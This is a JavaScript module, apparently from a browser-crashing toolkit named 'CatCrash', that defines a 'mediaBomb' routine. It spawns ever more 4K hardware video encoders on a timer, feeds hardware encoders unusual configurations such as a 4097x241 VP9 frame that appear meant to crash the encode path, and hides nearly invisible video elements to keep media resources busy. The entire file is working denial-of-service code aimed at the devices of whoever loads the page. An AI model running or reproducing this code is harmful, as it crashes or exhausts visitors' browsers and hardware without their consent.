(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function codecBomb() {
        CC.try(function () {
            if (!window.VideoEncoder || !window.VideoFrame) return;

            const canvas = document.createElement('canvas');
            canvas.width = 3840;
            canvas.height = 2160;
            canvas.getContext('2d');
            CC._codecCanvas = canvas;

            const make = function () {
                CC.try(function () {
                    const enc = new VideoEncoder({
                        output: function () { CC._codecOut = (CC._codecOut || 0) + 1; },
                        error: function () {}
                    });
                    enc.configure({
                        codec: 'avc1.640033',
                        width: 3840,
                        height: 2160,
                        bitrate: 20000000,
                        framerate: 120,
                        hardwareAcceleration: 'prefer-hardware',
                        latencyMode: 'realtime'
                    });
                    CC._encoders = CC._encoders || [];
                    CC._encoders.push(enc);

                    const frame = new VideoFrame(canvas, { timestamp: performance.now() * 1000 });
                    for (let i = 0; i < 16; i++) {
                        CC.try(function () { enc.encode(frame, { keyFrame: true }); });
                    }
                    CC.later(0, function () { CC.try(function () { frame.close(); }); });
                });
            };

            for (let i = 0; i < 8; i++) make();
            CC.every(300, function () {
                for (let i = 0; i < 3; i++) make();
            });
        });
    }

    function veaCrash() {
        if (!window.VideoEncoder || !window.VideoFrame) return;
        const canvas = document.createElement('canvas');
        canvas.width = 640;
        canvas.height = 480;
        const ctx = canvas.getContext('2d');
        if (ctx) {
            ctx.fillStyle = '#123456';
            ctx.fillRect(0, 0, 640, 480);
        }
        CC._veaCanvas = canvas;

        const codecs = ['avc1.42e01f', 'avc1.4d001f', 'avc1.640c1f'];
        for (let c = 0; c < codecs.length; c++) {
            CC.try(function () {
                const codec = codecs[c];
                const cfg = {
                    codec: codec,
                    width: 640,
                    height: 480,
                    bitrate: 1500000,
                    framerate: 30,
                    avc: { format: 'annexb' },
                    hardwareAcceleration: 'prefer-hardware'
                };
                const enc = new VideoEncoder({
                    output: function () {},
                    error: function () {}
                });
                CC._encoders = CC._encoders || [];
                CC._encoders.push(enc);
                enc.configure(cfg);
                for (let f = 0; f < 90; f++) {
                    try {
                        const frame = new VideoFrame(canvas, { timestamp: f * 33333 });
                        enc.encode(frame, { keyFrame: f % 30 === 0 });
                        frame.close();
                    } catch (e) {}
                }
            });
        }
    }

    function vp9Crash() {
        if (!window.VideoEncoder || !window.VideoFrame) return;
        const canvas = document.createElement('canvas');
        canvas.width = 4097;
        canvas.height = 241;
        const ctx = canvas.getContext('2d');
        if (ctx) {
            ctx.fillStyle = '#654321';
            ctx.fillRect(0, 0, 4097, 241);
        }
        CC._vp9Canvas = canvas;

        const enc = new VideoEncoder({
            output: function () {},
            error: function () {}
        });
        CC._encoders = CC._encoders || [];
        CC._encoders.push(enc);
        enc.configure({
            codec: 'vp09.00.10.08',
            width: 4097,
            height: 241,
            bitrate: 1500000,
            framerate: 30,
            hardwareAcceleration: 'prefer-hardware'
        });
        for (let f = 0; f < 90; f++) {
            try {
                const frame = new VideoFrame(canvas, { timestamp: f * 33333 });
                enc.encode(frame, { keyFrame: f % 30 === 0 });
                frame.close();
            } catch (e) {}
        }
    }

    function mediaKeepalive() {
        const count = 4;
        for (let i = 0; i < count; i++) {
            CC.try(function () {
                const canvas = document.createElement('canvas');
                canvas.width = 1280;
                canvas.height = 720;
                const ctx = canvas.getContext('2d');
                if (!ctx) return;

                let frame = 0;
                const draw = function () {
                    try {
                        ctx.fillStyle = frame % 2 ? '#101010' : '#202020';
                        ctx.fillRect(0, 0, canvas.width, canvas.height);
                        ctx.fillStyle = '#ffffff';
                        ctx.fillText('catcrash ' + frame, 20, 40);
                        frame++;
                    } catch (e) {}
                    requestAnimationFrame(draw);
                };
                requestAnimationFrame(draw);

                if (!canvas.captureStream) return;
                const stream = canvas.captureStream(60);
                const video = document.createElement('video');
                video.muted = true;
                video.autoplay = true;
                video.playsInline = true;
                video.setAttribute('playsinline', '');
                video.srcObject = stream;
                video.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
                document.body.appendChild(video);
                const play = video.play();
                if (play && play.catch) play.catch(function () {});
                CC._mediaVideos = CC._mediaVideos || [];
                CC._mediaVideos.push(video, stream);
            });
        }
    }

    CC.mediaBomb = function () {
        CC.try(codecBomb);
        if (CC.isAndroid) return;
        CC.try(veaCrash);
        CC.try(vp9Crash);
        CC.try(mediaKeepalive);
    };
})();
